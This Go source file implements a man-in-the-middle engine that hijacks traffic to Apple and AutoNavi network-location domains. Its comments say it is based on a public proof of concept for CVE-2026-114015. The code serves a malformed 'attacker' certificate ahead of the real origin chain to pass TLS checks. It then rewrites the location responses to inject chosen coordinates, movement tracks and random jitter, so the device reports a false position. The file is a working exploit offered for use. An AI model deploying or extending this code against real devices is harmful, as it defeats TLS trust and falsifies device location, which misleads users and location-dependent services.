package main

import (
	"bufio"
	"bytes"
	"context"
	"crypto/tls"
	"errors"
	"fmt"
	"io"
	"log"
	"math"
	"math/rand"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"sync"
	"time"
)

// defaultInterceptHosts 2.0 起拦截的 5 个 Apple 网络定位域名
// （来源于 CVE-2026-114015 公开 PoC：gs-loc 双域名 + gsp-ssl + 高德 bluedot 两个别名）。
var defaultInterceptHosts = []string{
	"gs-loc.apple.com",
	"gs-loc-cn.apple.com",
	"gsp-ssl.ls.apple.com",
	"bluedot.is.autonavi.com",
	"bluedot.is.autonavi.com.gds.alibabadns.com",
}

// ===================== 随机扰动（randomRadius，来源于 CVE-2026-114015 公开 PoC） =====================

// jitterCoord 在半径 radius 米的圆盘内做一次均匀随机偏移（来源于 CVE-2026-114015 公开 PoC）。
// radius<=0 或非法时原样返回、dist=0。返回按 1e-8 取整后的经纬度。
func jitterCoord(lat, lon, radius float64) (float64, float64, float64) {
	if !(radius > 0) || math.IsNaN(radius) || math.IsInf(radius, 0) {
		return lat, lon, 0
	}
	dist := math.Sqrt(rand.Float64()) * radius
	bearing := 2 * math.Pi * rand.Float64()
	const earthRadiusMeters = 6378137.0
	d := dist / earthRadiusMeters
	lat1 := lat * math.Pi / 180
	lon1 := lon * math.Pi / 180
	lat2 := math.Asin(math.Sin(lat1)*math.Cos(d) + math.Cos(lat1)*math.Sin(d)*math.Cos(bearing))
	lon2 := lon1 + math.Atan2(math.Sin(bearing)*math.Sin(d)*math.Cos(lat1), math.Cos(d)-math.Sin(lat1)*math.Sin(lat2))
	lon2 = math.Mod(lon2+3*math.Pi, 2*math.Pi) - math.Pi
	return round8(180 * lat2 / math.Pi), round8(180 * lon2 / math.Pi), dist
}

func round8(v float64) float64 { return math.Round(v*1e8) / 1e8 }

// ===================== 上游拨号（独立 DNS，绕过本机 dnsmasq 劫持） =====================

// newUpstreamDialer 返回一个总是经 upstreamDNS 解析域名的 DialContext。
// 路由器上 dnsmasq 已把 5 个定位域名劫持到本机，若用系统解析会自连。
func newUpstreamDialer(upstreamDNS string) func(ctx context.Context, network, addr string) (net.Conn, error) {
	resolver := &net.Resolver{
		PreferGo: true,
		Dial: func(ctx context.Context, network, _ string) (net.Conn, error) {
			d := net.Dialer{Timeout: 5 * time.Second}
			return d.DialContext(ctx, "udp", upstreamDNS)
		},
	}
	dialer := &net.Dialer{Timeout: 10 * time.Second, KeepAlive: 30 * time.Second}
	return func(ctx context.Context, network, addr string) (net.Conn, error) {
		host, port, err := net.SplitHostPort(addr)
		if err != nil {
			return nil, err
		}
		if ip := net.ParseIP(host); ip != nil {
			return dialer.DialContext(ctx, network, addr)
		}
		ips, err := resolver.LookupIPAddr(ctx, host)
		if err != nil || len(ips) == 0 {
			return nil, fmt.Errorf("解析 %s 失败: %w", host, err)
		}
		return dialer.DialContext(ctx, network, net.JoinHostPort(ips[0].IP.String(), port))
	}
}

// ===================== 引擎配置与结构 =====================

type mitmConfig struct {
	upstreamDNS string
	control     bool
	lanIP       string
	logger      *log.Logger
	// dial 仅测试注入；生产走 newUpstreamDialer(upstreamDNS)
	dial func(ctx context.Context, network, addr string) (net.Conn, error)
}

type mitmEngine struct {
	cfg       mitmConfig
	attacker  tls.Certificate
	intercept map[string]bool
	chains    *chainCache
	transport *http.Transport
	dial      func(ctx context.Context, network, addr string) (net.Conn, error)
	store     *store
	routes    *routeStore
	local     http.Handler
	lanIP     string
	log       *log.Logger
}

func newMitmEngine(cfg mitmConfig, st *store, routes *routeStore) (*mitmEngine, error) {
	if cfg.logger == nil {
		cfg.logger = log.Default()
	}
	attacker, err := generateAttacker(cfg.control)
	if err != nil {
		return nil, fmt.Errorf("generate attacker certificate: %w", err)
	}
	dial := cfg.dial
	if dial == nil {
		dial = newUpstreamDialer(cfg.upstreamDNS)
	}
	e := &mitmEngine{
		cfg:       cfg,
		attacker:  attacker,
		intercept: make(map[string]bool),
		dial:      dial,
		store:     st,
		routes:    routes,
		log:       cfg.logger,
		local:     newAdminMux(st, "", routes),
	}
	for _, h := range defaultInterceptHosts {
		if n := normalizeHost(h); n != "" {
			e.intercept[n] = true
		}
	}
	e.lanIP = cfg.lanIP
	if e.lanIP == "" {
		e.lanIP = detectLANIP()
	}
	e.chains = newChainCache(e.fetchChain, time.Hour)
	// 上游连接不复用：Apple 边缘节点数秒内就断开空闲 TLS 连接，而复用已死连接
	// 会让 POST /clls/wloc 偶发 502（Go 不会重试非幂等请求）。
	e.transport = &http.Transport{
		Proxy:                 nil,
		DialContext:           dial,
		TLSClientConfig:       &tls.Config{MinVersion: tls.VersionTLS12, InsecureSkipVerify: true},
		ForceAttemptHTTP2:     false,
		DisableCompression:    true,
		DisableKeepAlives:     true,
		TLSHandshakeTimeout:   10 * time.Second,
		ResponseHeaderTimeout: 30 * time.Second,
		ExpectContinueTimeout: 2 * time.Second,
	}
	return e, nil
}

func normalizeHost(h string) string {
	h = strings.TrimSpace(strings.ToLower(h))
	h = strings.TrimSuffix(h, ".")
	return h
}

// hostOnly 去掉可选端口与方括号。
func hostOnly(hostport string) string {
	hostport = strings.TrimSpace(hostport)
	if h, _, err := net.SplitHostPort(hostport); err == nil {
		return normalizeHost(h)
	}
	return normalizeHost(strings.Trim(hostport, "[]"))
}

func (e *mitmEngine) isInterceptHost(host string) bool {
	return e.intercept[normalizeHost(host)]
}

// isSettingsHost 只有 gs-loc 双域名在 MITM 链路上本地应答设置 API（兼容 v1 选点页）。
func isSettingsHost(host string) bool {
	h := normalizeHost(host)
	return h == "gs-loc.apple.com" || h == "gs-loc-cn.apple.com"
}

func (e *mitmEngine) isRelocRequest(host, path string) bool {
	return e.isInterceptHost(host) && strings.HasPrefix(path, "/clls/wloc")
}

// isLocalPath 判断经 MITM 收到的请求是否由本机直接应答（选点页 / 设置 API / GPX）。
func isLocalPath(host, path string) bool {
	if path == "/wloc-ui" || strings.HasPrefix(path, "/wloc-ui/") {
		return true
	}
	if !isSettingsHost(host) {
		return false
	}
	switch {
	case path == "/wloc-settings/save", path == "/reloc-settings/save",
		path == "/wloc-settings/elevation",
		strings.HasPrefix(path, "/wloc-settings/gpx/"):
		return true
	}
	return false
}

func (e *mitmEngine) isPageHost(host string) bool {
	h := normalizeHost(host)
	switch h {
	case "reloc.setup", "reloc.local", "reloc", "wlocop.setup", "wlocop.local", "localhost", "127.0.0.1", "::1":
		return true
	}
	return e.lanIP != "" && h == normalizeHost(e.lanIP)
}

// ===================== 源站证书链缓存 =====================

type chainEntry struct {
	chain   [][]byte
	expires time.Time
}

type chainCache struct {
	mu      sync.Mutex
	entries map[string]chainEntry
	ttl     time.Duration
	fetch   func(host, port string) ([][]byte, error)
}

func newChainCache(fetch func(host, port string) ([][]byte, error), ttl time.Duration) *chainCache {
	if ttl <= 0 {
		ttl = time.Hour
	}
	return &chainCache{entries: make(map[string]chainEntry), ttl: ttl, fetch: fetch}
}

func (c *chainCache) get(host, port string) ([][]byte, error) {
	key := net.JoinHostPort(host, port)
	c.mu.Lock()
	en, ok := c.entries[key]
	c.mu.Unlock()
	if ok && time.Now().Before(en.expires) {
		return en.chain, nil
	}
	chain, err := c.fetch(host, port)
	if err != nil {
		return nil, err
	}
	c.mu.Lock()
	if existing, ok := c.entries[key]; ok && time.Now().Before(existing.expires) {
		c.mu.Unlock()
		return existing.chain, nil
	}
	c.entries[key] = chainEntry{chain: chain, expires: time.Now().Add(c.ttl)}
	c.mu.Unlock()
	return chain, nil
}

// fetchChain 从真实源站抓取证书链（经上游 DNS，绕过本机劫持；不校验证书，
// 因为我们是中继方，转发的是源站原始链）。
func (e *mitmEngine) fetchChain(host, port string) ([][]byte, error) {
	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()
	raw, err := e.dial(ctx, "tcp", net.JoinHostPort(host, port))
	if err != nil {
		return nil, err
	}
	defer raw.Close()
	_ = raw.SetDeadline(time.Now().Add(15 * time.Second))
	tc := tls.Client(raw, &tls.Config{
		ServerName:         host,
		InsecureSkipVerify: true,
		MinVersion:         tls.VersionTLS12,
		NextProtos:         []string{"http/1.1"},
	})
	if err := tc.Handshake(); err != nil {
		return nil, err
	}
	peers := tc.ConnectionState().PeerCertificates
	if len(peers) == 0 {
		return nil, errors.New("origin sent no certificates")
	}
	chain := make([][]byte, len(peers))
	for i, cert := range peers {
		chain[i] = append([]byte(nil), cert.Raw...)
	}
	return chain, nil
}

// ===================== :443 SNI 拦截监听（dnsmasq 劫持后的入口） =====================

// serveListener 接收连接并按 SNI 分流：命中拦截域名 → 畸形证书 MITM；
// 其余域名 → 原样透传到真实源站。
func (e *mitmEngine) serveListener(ln net.Listener) {
	for {
		conn, err := ln.Accept()
		if err != nil {
			return
		}
		go e.handleTLSConn(conn)
	}
}

func (e *mitmEngine) handleTLSConn(conn net.Conn) {
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(30 * time.Second))
	raw, sni, err := readClientHello(conn)
	if err != nil {
		e.log.Printf("[tls] 读取 ClientHello 失败 from=%s: %v", conn.RemoteAddr(), err)
		return
	}
	_ = conn.SetDeadline(time.Time{})
	host := normalizeHost(sni)
	if host == "" {
		e.log.Printf("[tls] ClientHello 无 SNI from=%s，无法路由，关闭", conn.RemoteAddr())
		return
	}
	client := net.Conn(conn)
	if len(raw) > 0 {
		client = &prefixConn{Conn: conn, prefix: raw}
	}
	if e.isInterceptHost(host) {
		chain, err := e.chains.get(host, "443")
		if err != nil {
			e.log.Printf("[tls] %s: 获取源站证书链失败: %v", host, err)
			return
		}
		mode := "畸形证书"
		if e.cfg.control {
			mode = "对照组自签证书"
		}
		e.log.Printf("[tls] %s: 使用%s MITM（真实证书链 %d 张）", host, mode, len(chain))
		e.serveMITM(client, host, chain)
		return
	}
	// 未命中：按 SNI 直通源站（不解析 TLS，纯 TCP 转发）
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	dst, err := e.dial(ctx, "tcp", net.JoinHostPort(host, "443"))
	cancel()
	if err != nil {
		e.log.Printf("[tls] %s: 直连源站失败: %v", host, err)
		return
	}
	defer dst.Close()
	if _, err := dst.Write(raw); err != nil {
		return
	}
	tunnelConns(conn, dst)
}

// serveMITM 用「畸形叶 + 真实源站链」完成 TLS 握手，随后按 HTTP/1.1 循环处理请求。
func (e *mitmEngine) serveMITM(raw net.Conn, host string, chain [][]byte) {
	certs := make([][]byte, 0, 1+len(chain))
	certs = append(certs, e.attacker.Certificate[0])
	certs = append(certs, chain...)
	tlsConn := tls.Server(raw, &tls.Config{
		Certificates: []tls.Certificate{{
			Certificate: certs,
			PrivateKey:  e.attacker.PrivateKey,
		}},
		MinVersion: tls.VersionTLS12,
		// NextProtos 留空：强制 HTTP/1.1，与 CVE-2026-114015 PoC 一致，响应改写循环最简单，
		// Apple 的 TLS 栈会自然回退到 HTTP/1.1。
	})
	_ = tlsConn.SetDeadline(time.Now().Add(20 * time.Second))
	if err := tlsConn.Handshake(); err != nil {
		e.log.Printf("[tls] TLS 握手失败 %s from=%s: %v", host, raw.RemoteAddr(), err)
		return
	}
	st := tlsConn.ConnectionState()
	e.log.Printf("[tls] 握手成功 %s %s/%s sni=%q", host, tls.VersionName(st.Version), tls.CipherSuiteName(st.CipherSuite), st.ServerName)
	_ = tlsConn.SetDeadline(time.Time{})
	defer tlsConn.Close()
	e.serveMITMHTTP(tlsConn, host)
}

func (e *mitmEngine) serveMITMHTTP(conn net.Conn, host string) {
	br := bufio.NewReader(conn)
	for {
		_ = conn.SetReadDeadline(time.Now().Add(120 * time.Second))
		req, err := http.ReadRequest(br)
		if err != nil {
			if !errors.Is(err, io.EOF) && !isClosedError(err) {
				e.log.Printf("[req] 读取请求失败 %s: %v", host, err)
			}
			return
		}
		if strings.EqualFold(strings.TrimSpace(req.Header.Get("Expect")), "100-continue") {
			_, _ = io.WriteString(conn, "HTTP/1.1 100 Continue\r\n\r\n")
		}
		logRequest(host, req)

		if isLocalPath(host, req.URL.Path) {
			resp := e.localResponse(req)
			resp.Close = req.Close
			_ = conn.SetWriteDeadline(time.Now().Add(30 * time.Second))
			if err := resp.Write(conn); err != nil {
				return
			}
			if req.Close {
				return
			}
			continue
		}

		resp, err := e.forwardAndPatch(req, host)
		if err != nil {
			e.log.Printf("[proxy] 转发失败 %s %s %s: %v", host, req.Method, req.URL.RequestURI(), err)
			writeHTTPError(conn, http.StatusBadGateway, "Bad Gateway")
			return
		}
		resp.Request = req
		resp.Close = req.Close
		_ = conn.SetWriteDeadline(time.Now().Add(60 * time.Second))
		if err := resp.Write(conn); err != nil {
			e.log.Printf("[proxy] 写响应失败 %s: %v", host, err)
			return
		}
		if req.Close {
			return
		}
	}
}

// localResponse 用与 admin 端口相同的 mux 在内存里生成响应（供 MITM 链路本地应答）。
func (e *mitmEngine) localResponse(req *http.Request) *http.Response {
	rec := httptest.NewRecorder()
	// 复制请求，避免 mux 修改原请求影响调用方
	r2 := req.Clone(req.Context())
	e.local.ServeHTTP(rec, r2)
	body := rec.Body.Bytes()
	h := rec.Header().Clone()
	res := &http.Response{
		Status:        fmt.Sprintf("%d %s", rec.Code, http.StatusText(rec.Code)),
		StatusCode:    rec.Code,
		Proto:         "HTTP/1.1",
		ProtoMajor:    1,
		ProtoMinor:    1,
		Header:        h,
		Body:          io.NopCloser(bytes.NewReader(body)),
		ContentLength: int64(len(body)),
		Request:       req,
	}
	res.Header.Del("Transfer-Encoding")
	res.Header.Del("Connection")
	return res
}

// forwardAndPatch 转发到真实源站；仅对拦截域名的 /clls/wloc 200 响应改写坐标。
func (e *mitmEngine) forwardAndPatch(req *http.Request, host string) (*http.Response, error) {
	ctx, cancel := context.WithTimeout(context.Background(), 60*time.Second)
	defer cancel()
	out := cloneRequestForOrigin(req, host, "https").WithContext(ctx)
	resp, err := e.transport.RoundTrip(out)
	if err != nil {
		return nil, err
	}
	body, err := io.ReadAll(resp.Body)
	resp.Body.Close()
	if err != nil {
		return nil, err
	}

	finalBody := body
	if e.isRelocRequest(host, req.URL.Path) {
		s := e.store.get()
		if !s.Enabled {
			e.log.Printf("[patch] 透传（未启用/未设置坐标）%s%s", host, req.URL.Path)
		} else if resp.StatusCode != http.StatusOK {
			e.log.Printf("[patch] 透传（源站状态 %d）%s%s", resp.StatusCode, host, req.URL.Path)
		} else {
			lat, lon, alt, tracing := resolveWlocCoord(s, e.routes, time.Now())
			// 随机扰动（randomRadius）：每次响应在目标点半径内做一次均匀圆盘偏移
			jlat, jlon, dist := jitterCoord(lat, lon, s.RandomRadius)
			patched, changed, err := patchWloc(body, jlat, jlon, s.horizontalAcc(), alt, s.verticalAcc())
			if err != nil {
				dumpPatchFailure(body, err)
			} else if changed {
				finalBody = patched
				if tracing {
					e.log.Printf("[route] 轨迹注入 -> lat=%v lon=%v alt=%v", jlat, jlon, alt)
				}
				e.log.Printf("[patch] 已改写 WLOC %s%s: lat=%.6f lon=%.6f acc=%dm alt=%v vacc=%dm 扰动=%.1fm",
					host, req.URL.Path, jlat, jlon, s.horizontalAcc(), alt, s.verticalAcc(), dist)
			} else {
				e.log.Printf("[patch] 透传未改写 gzip=%v len=%d", isGzipBytes(body), len(body))
			}
		}
	}
	finalizeResponse(resp, req, finalBody)
	return resp, nil
}

func isGzipBytes(b []byte) bool { return len(b) >= 2 && b[0] == 0x1f && b[1] == 0x8b }

func dumpPatchFailure(body []byte, err error) {
	diag := body
	if isGzipBytes(body) {
		if gz, gerr := gunzipData(body); gerr == nil {
			diag = gz
		}
	}
	n := len(diag)
	if n > 48 {
		n = 48
	}
	log.Printf("[patch] 改写失败: %v（保持原响应）body[%d]=%x", err, len(diag), diag[:n])
}

func finalizeResponse(resp *http.Response, req *http.Request, finalBody []byte) {
	origCL := resp.ContentLength
	h := resp.Header
	h.Del("Transfer-Encoding")
	h.Del("Content-Length")
	h.Del("Connection")
	resp.TransferEncoding = nil
	resp.Proto = "HTTP/1.1"
	resp.ProtoMajor = 1
	resp.ProtoMinor = 1

	switch {
	case req.Method == http.MethodHead:
		resp.Body = http.NoBody
		if origCL >= 0 {
			resp.ContentLength = origCL
		} else {
			resp.ContentLength = 0
		}
	case resp.StatusCode == http.StatusNoContent || resp.StatusCode == http.StatusNotModified ||
		(resp.StatusCode >= 100 && resp.StatusCode < 200):
		resp.Body = http.NoBody
		resp.ContentLength = 0
	default:
		resp.Body = io.NopCloser(bytes.NewReader(finalBody))
		resp.ContentLength = int64(len(finalBody))
	}
}

func cloneRequestForOrigin(req *http.Request, authority, scheme string) *http.Request {
	out := new(http.Request)
	*out = *req
	if req.URL != nil {
		u := *req.URL
		out.URL = &u
	} else {
		out.URL = &url.URL{}
	}
	out.Header = req.Header.Clone()
	out.RequestURI = ""
	out.URL.Scheme = scheme
	out.URL.Host = authority
	if out.Host == "" {
		out.Host = authority
	}
	for _, value := range out.Header.Values("Connection") {
		for _, name := range strings.Split(value, ",") {
			if name = strings.TrimSpace(name); name != "" {
				out.Header.Del(name)
			}
		}
	}
	out.Header.Del("Connection")
	out.Header.Del("Proxy-Connection")
	out.Header.Del("Proxy-Authorization")
	out.Header.Del("Proxy-Authenticate")
	out.Header.Del("Keep-Alive")
	out.Header.Del("Te")
	out.Header.Del("Trailer")
	out.Header.Del("Upgrade")
	out.Close = false
	return out
}

// ===================== HTTP CONNECT 代理监听（可选，Wi-Fi 手动代理 / Surge 等） =====================

func (e *mitmEngine) serveProxyListener(ln net.Listener) {
	for {
		conn, err := ln.Accept()
		if err != nil {
			return
		}
		go e.handleProxyConn(conn)
	}
}

func (e *mitmEngine) handleProxyConn(conn net.Conn) {
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(60 * time.Second))

	br := bufio.NewReader(conn)
	req, err := http.ReadRequest(br)
	if err != nil {
		return
	}

	if req.Method == http.MethodConnect {
		host, port, err := splitTarget(req.RequestURI)
		if err != nil {
			writeHTTPError(conn, http.StatusBadRequest, "Bad Request")
			return
		}
		normHost := normalizeHost(host)
		if e.isInterceptHost(normHost) && port == "443" {
			chain, err := e.chains.get(normHost, port)
			if err != nil {
				e.log.Printf("[proxy] CONNECT %s: 获取源站证书链失败: %v", req.RequestURI, err)
				writeHTTPError(conn, http.StatusBadGateway, "Bad Gateway")
				return
			}
			if _, err := io.WriteString(conn, "HTTP/1.1 200 Connection Established\r\n\r\n"); err != nil {
				return
			}
			raw := net.Conn(conn)
			if br.Buffered() > 0 {
				prefix := make([]byte, br.Buffered())
				if _, err := io.ReadFull(br, prefix); err != nil {
					return
				}
				raw = &prefixConn{Conn: conn, prefix: prefix}
			}
			_ = conn.SetDeadline(time.Time{})
			mode := "畸形证书"
			if e.cfg.control {
				mode = "对照组自签名证书"
			}
			e.log.Printf("[proxy] CONNECT %s: 使用%s MITM（真实证书链 %d 张）", req.RequestURI, mode, len(chain))
			e.serveMITM(raw, normHost, chain)
			return
		}
		if _, err := io.WriteString(conn, "HTTP/1.1 200 Connection Established\r\n\r\n"); err != nil {
			return
		}
		raw := net.Conn(conn)
		if br.Buffered() > 0 {
			prefix := make([]byte, br.Buffered())
			if _, err := io.ReadFull(br, prefix); err != nil {
				return
			}
			raw = &prefixConn{Conn: conn, prefix: prefix}
		}
		_ = conn.SetDeadline(time.Time{})
		e.tunnel(raw, host, port)
		return
	}

	e.handlePlainHTTP(conn, br, req)
}

func (e *mitmEngine) handlePlainHTTP(conn net.Conn, br *bufio.Reader, req *http.Request) {
	defer conn.Close()
	authority := req.URL.Host
	if authority == "" {
		authority = req.Host
	}
	if authority == "" {
		writeHTTPError(conn, http.StatusBadRequest, "Bad Request")
		return
	}
	host := hostOnly(authority)
	if e.isPageHost(host) || host == normalizeHost(e.lanIP) {
		_ = req.Body.Close()
		resp := e.localResponse(req)
		resp.Close = true
		_ = resp.Write(conn)
		return
	}

	ctx, cancel := context.WithTimeout(context.Background(), 60*time.Second)
	defer cancel()
	if strings.EqualFold(strings.TrimSpace(req.Header.Get("Expect")), "100-continue") {
		_, _ = io.WriteString(conn, "HTTP/1.1 100 Continue\r\n\r\n")
	}
	out := cloneRequestForOrigin(req, authority, "http").WithContext(ctx)
	resp, err := e.transport.RoundTrip(out)
	if err != nil {
		e.log.Printf("[proxy] HTTP %s %s: 转发失败: %v", req.Method, req.URL.String(), err)
		writeHTTPError(conn, http.StatusBadGateway, "Bad Gateway")
		return
	}
	body, err := io.ReadAll(resp.Body)
	resp.Body.Close()
	if err != nil {
		writeHTTPError(conn, http.StatusBadGateway, "Bad Gateway")
		return
	}
	finalizeResponse(resp, req, body)
	resp.Request = req
	resp.Close = true
	_ = resp.Write(conn)
}

func (e *mitmEngine) tunnel(client net.Conn, host, port string) {
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	dst, err := e.dial(ctx, "tcp", net.JoinHostPort(host, port))
	cancel()
	if err != nil {
		e.log.Printf("[proxy] 代理 %s:%s: 连接目标失败: %v", host, port, err)
		return
	}
	defer dst.Close()
	e.log.Printf("[proxy] 代理 %s:%s: 直通隧道", host, port)
	tunnelConns(client, dst)
}

// ===================== 隧道与工具 =====================

func tunnelConns(a, b net.Conn) {
	done := make(chan struct{}, 2)
	go func() {
		_, _ = io.Copy(b, a)
		closeWrite(b)
		done <- struct{}{}
	}()
	go func() {
		_, _ = io.Copy(a, b)
		closeWrite(a)
		done <- struct{}{}
	}()
	<-done
	<-done
}

func closeWrite(c net.Conn) {
	if cw, ok := c.(interface{ CloseWrite() error }); ok {
		_ = cw.CloseWrite()
	}
}

type prefixConn struct {
	net.Conn
	prefix []byte
}

func (c *prefixConn) Read(p []byte) (int, error) {
	if len(c.prefix) > 0 {
		n := copy(p, c.prefix)
		c.prefix = c.prefix[n:]
		return n, nil
	}
	return c.Conn.Read(p)
}

func (c *prefixConn) CloseWrite() error {
	if cw, ok := c.Conn.(interface{ CloseWrite() error }); ok {
		return cw.CloseWrite()
	}
	return nil
}

func splitTarget(target string) (string, string, error) {
	host, port, err := net.SplitHostPort(target)
	if err == nil {
		if host == "" {
			return "", "", errors.New("empty host")
		}
		if port == "" {
			port = "443"
		}
		return host, port, nil
	}
	host = strings.Trim(target, "[]")
	if host == "" {
		return "", "", errors.New("empty host")
	}
	return host, "443", nil
}

func writeHTTPError(w io.Writer, code int, text string) {
	_, _ = fmt.Fprintf(w, "HTTP/1.1 %d %s\r\nContent-Length: 0\r\nConnection: close\r\n\r\n", code, text)
}

func isClosedError(err error) bool {
	if err == nil {
		return false
	}
	if errors.Is(err, net.ErrClosed) || errors.Is(err, io.ErrClosedPipe) {
		return true
	}
	s := err.Error()
	return strings.Contains(s, "use of closed network connection") || strings.Contains(s, "connection reset by peer")
}

func logRequest(host string, r *http.Request) {
	ua := r.Header.Get("User-Agent")
	if len(ua) > 60 {
		ua = ua[:60]
	}
	log.Printf("[req] host=%s %s %s proto=%s len=%d ua=%q",
		host, r.Method, r.URL.RequestURI(), r.Proto, r.ContentLength, ua)
}

// detectLANIP 选一个真实 LAN 接口（Wi-Fi / Ethernet）的 IPv4，避开 VPN / 虚拟隧道。
func detectLANIP() string {
	ifaces, err := net.Interfaces()
	if err == nil {
		bestScore := -1 << 30
		bestIP := ""
		for _, iface := range ifaces {
			if iface.Flags&net.FlagUp == 0 || iface.Flags&net.FlagLoopback != 0 {
				continue
			}
			name := iface.Name
			if isVirtualInterface(name) {
				continue
			}
			addrs, err := iface.Addrs()
			if err != nil {
				continue
			}
			physical := strings.HasPrefix(name, "en") || strings.HasPrefix(name, "eth") ||
				strings.HasPrefix(name, "wl")
			for _, addr := range addrs {
				ipnet, ok := addr.(*net.IPNet)
				if !ok {
					continue
				}
				ip4 := ipnet.IP.To4()
				if ip4 == nil || ip4.IsLoopback() || ip4.IsLinkLocalUnicast() {
					continue
				}
				score := 0
				if physical {
					score += 10
				}
				switch {
				case ip4[0] == 192 && ip4[1] == 168:
					score += 5
				case ip4[0] == 10:
					score += 4
				case ip4[0] == 172 && ip4[1] >= 16 && ip4[1] <= 31:
					score += 3
				case ip4.IsPrivate():
					score += 1
				default:
					score -= 2
				}
				if score > bestScore {
					bestScore = score
					bestIP = ip4.String()
				}
			}
		}
		if bestIP != "" {
			return bestIP
		}
	}
	if conn, err := net.DialTimeout("udp4", "1.1.1.1:80", time.Second); err == nil {
		defer conn.Close()
		if local, ok := conn.LocalAddr().(*net.UDPAddr); ok && !local.IP.IsLoopback() {
			return local.IP.String()
		}
	}
	addrs, err := net.InterfaceAddrs()
	if err != nil {
		return ""
	}
	for _, addr := range addrs {
		ipnet, ok := addr.(*net.IPNet)
		if ok && !ipnet.IP.IsLoopback() && ipnet.IP.To4() != nil {
			return ipnet.IP.String()
		}
	}
	return ""
}

func isVirtualInterface(name string) bool {
	for _, prefix := range []string{
		"utun", "tun", "tap", "wg", "ipsec", "ppp", "gif", "stf",
		"docker", "br-", "veth", "virbr", "vmnet", "vmenet", "bridge",
		"awdl", "llw", "anpi", "ap", "nan",
	} {
		if strings.HasPrefix(name, prefix) {
			return true
		}
	}
	return false
}
